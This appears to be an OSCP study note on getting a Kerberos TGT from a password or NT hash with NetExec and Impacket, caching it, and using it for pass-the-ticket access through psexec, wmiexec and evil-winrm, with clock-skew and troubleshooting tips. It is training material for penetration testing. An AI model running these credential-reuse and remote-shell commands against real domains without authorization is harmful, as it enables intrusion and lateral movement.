---
title: Kerberos TGT acquisition
description: Request a Kerberos TGT from a password or NT hash, cache it with KRB5CCNAME,
  verify it with klist, then authenticate with -k when a host blocks NTLM but allows Kerberos.
tags:
  - oscp
  - techniques
  - windows
  - active-directory
  - kerberos
  - tickets
  - netexec
  - impacket
---

# Kerberos TGT acquisition

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]] · [[OSCP/06-Active-Directory/README|AD workflow]] · reuse via [[OSCP/05-Windows-Escalation/Remote-Access|remote access]]

> [!note] When to use
> A **Ticket-Granting Ticket (TGT)** is your Kerberos session key. Acquire one when a host **blocks NTLM but allows Kerberos**, when a tool needs `-k`, or to set up **pass-the-ticket** lateral movement. You need either a valid **password** or **NT hash** (overpass-the-hash), and the target reached by its **FQDN** — Kerberos authenticates to names, not IPs.

The flow is always the same: **request → cache → verify → use**.

## 1. Request a TGT

From a password, with NetExec. `--generate-tgt <USERNAME>` writes `<USERNAME>.ccache` to the current directory:

```bash
nxc smb <DC_FQDN> -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' -k --generate-tgt <USERNAME>
```

From a password or NT hash, with Impacket. Passing `-hashes :<NTLM_HASH>` is **overpass-the-hash** — it turns an NT hash into a Kerberos ticket:

```bash
impacket-getTGT <DOMAIN>/<USERNAME>:'<PASSWORD>'           # from a password
impacket-getTGT <DOMAIN>/<USERNAME> -hashes :<NTLM_HASH>   # from an NT hash (overpass-the-hash)
```

For a **machine account**, append `$` to the name and use its password or hash:

```bash
nxc smb <DC_FQDN> -d <DOMAIN> -u '<HOSTNAME>$' -p '<HOST_PASSWORD>' -k --generate-tgt '<HOSTNAME>$'
```

> [!warning] Clock skew — the #1 cause of failure
> Kerberos rejects a ticket when the client clock differs from the DC by more than ~5 minutes (`KRB_AP_ERR_SKEW`). Prefix the request with `faketime` to offset your local time instead of changing the system clock:
> ```bash
> faketime 'now + 7 hours' impacket-getTGT <DOMAIN>/<USERNAME>:'<PASSWORD>'
> faketime 'now + 7 hours' nxc smb <DC_FQDN> -d <DOMAIN> -u '<HOSTNAME>$' -p '<HOST_PASSWORD>' -k --generate-tgt '<HOSTNAME>$'
> ```
> Find the offset with `ntpdate -q <DC_IP>` or `nxc smb <DC> --generate-tgt` output, then carry the same `faketime` prefix through every later command in the session.

## 2. Point tools at the cache

`KRB5CCNAME` tells every Kerberos-aware tool which ticket to use. Use an **absolute path** so it still resolves after you `cd`:

```bash
export KRB5CCNAME="$(realpath <USERNAME>.ccache)"
```

## 3. Verify the ticket

```bash
klist
```

```text
Ticket cache: FILE:<USERNAME>.ccache
Default principal: <USERNAME>@<REALM>

Valid starting     Expires            Service principal
... krbtgt/<REALM>@<REALM>
```

A listed `krbtgt/<REALM>@<REALM>` principal confirms a working TGT. Empty or expired cache → re-run step 1 (check clock skew first).

## 4. Authenticate with the ticket

With the cache exported, add `-k` (and `-no-pass` for Impacket) — no password or hash on the wire:

```bash
nxc smb <DC_FQDN> -k --use-kcache                           # NetExec reads KRB5CCNAME
impacket-psexec <DOMAIN>/<USERNAME>@<DC_FQDN> -k -no-pass   # Kerberos shell
impacket-wmiexec <DOMAIN>/<USERNAME>@<DC_FQDN> -k -no-pass  # quieter alternative
evil-winrm -i <DC_FQDN> -r <REALM>                          # WinRM over Kerberos
```

> [!tip] Always target the FQDN
> Kerberos binds tickets to service principal names, so `-k` against a bare IP fails with `Server not found in Kerberos database`. Add the host to `/etc/hosts` (`<DC_IP>  <DC_FQDN> <DOMAIN>`) and only ever reference it by name.

### Evil-WinRM over Kerberos

Evil-WinRM reads the exported cache and requests an `HTTP/<TARGET_FQDN>` service ticket for you — no `-u`/`-p` needed. The realm passed to `-r` must be **uppercase**.

```bash
export KRB5CCNAME=FILE:/tmp/<USERNAME>.ccache     # FILE: prefix + absolute path
evil-winrm -i <TARGET_FQDN> -r <REALM>            # WinRM over HTTP  (5985)
evil-winrm -i <TARGET_FQDN> -r <REALM> -S         # WinRM over HTTPS (5986)
```

This needs a working `/etc/krb5.conf`. With Kerberos SRV records resolving in DNS you do not have to hardcode a KDC — let it discover:

```ini
[libdefaults]
    default_realm = <REALM>
    dns_lookup_realm = false
    dns_lookup_kdc = true
    rdns = false
```

> [!tip] Inline krb5.conf
> No root / do not want to edit `/etc/krb5.conf`? Point at a throwaway one: `KRB5_CONFIG=./krb5.conf evil-winrm ...` — see [[OSCP/03-Initial-Access/Access-and-Transfers#Inline krb5.conf without editing /etc/krb5.conf|the inline-config trick]].

If the connection fails, confirm Kerberos can mint the service ticket, then re-check the cache:

```bash
kvno HTTP/<TARGET_FQDN>                                       # force the HTTP SPN ticket request
klist                                                         # HTTP/<TARGET_FQDN> should now be listed
KRB5_TRACE=/dev/stderr evil-winrm -i <TARGET_FQDN> -r <REALM> # full Kerberos exchange trace
```

A clean TGT and DNS discovery are only the first half — the remaining unknowns are target connectivity, HTTP SPN resolution, WinRM being enabled, and your account holding **Remote Management Users** rights on the host.

## Troubleshooting

| Error | Cause | Fix |
|-------|-------|-----|
| `KRB_AP_ERR_SKEW` / clock skew too great | Client/DC time drift > 5 min | `faketime` offset (see callout above) |
| `Server not found in Kerberos database` | Target reached by IP, or SPN mismatch | Use the **FQDN**; add it to `/etc/hosts` |
| `No Kerberos credentials available` | `KRB5CCNAME` unset or cache empty/expired | Re-export the ccache, or re-request the TGT |
| `KDC_ERR_PREAUTH_FAILED` | Wrong password/hash | Re-check the credential |
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` on `HTTP/<host>` | SPN not registered, or wrong FQDN | Verify the host's FQDN; test with `kvno HTTP/<TARGET_FQDN>` |
| Evil-WinRM hangs or `401` | WinRM disabled, or no remote-management rights | Confirm 5985/5986 open and account is in **Remote Management Users** |

## Proof

A TGT alone is not proof — show what it unlocked: `klist` with a valid `krbtgt` principal, then the authenticated action it enabled (`whoami`, a dumped hash, a shell). Record the ticket's expiry and remove the `.ccache` on cleanup.

## See also

- [[OSCP/Reference/Active-Directory|Active Directory reference]] — overpass-the-hash, pass-the-ticket, NetExec Kerberos flags
- [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]] · [[OSCP/06-Active-Directory/09-Silver-Ticket|Silver Ticket]] — forged tickets
- [[OSCP/07-Pivoting/Pivoting-and-Lateral-Movement|Pivoting and lateral movement]] — ticket-based lateral movement
- [[Writeups/HTB-Machines/theFrizz-TGT|theFrizz]] · [[Writeups/HTB-Machines/Pirate-Writeup|Pirate]] · [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp]] — worked examples
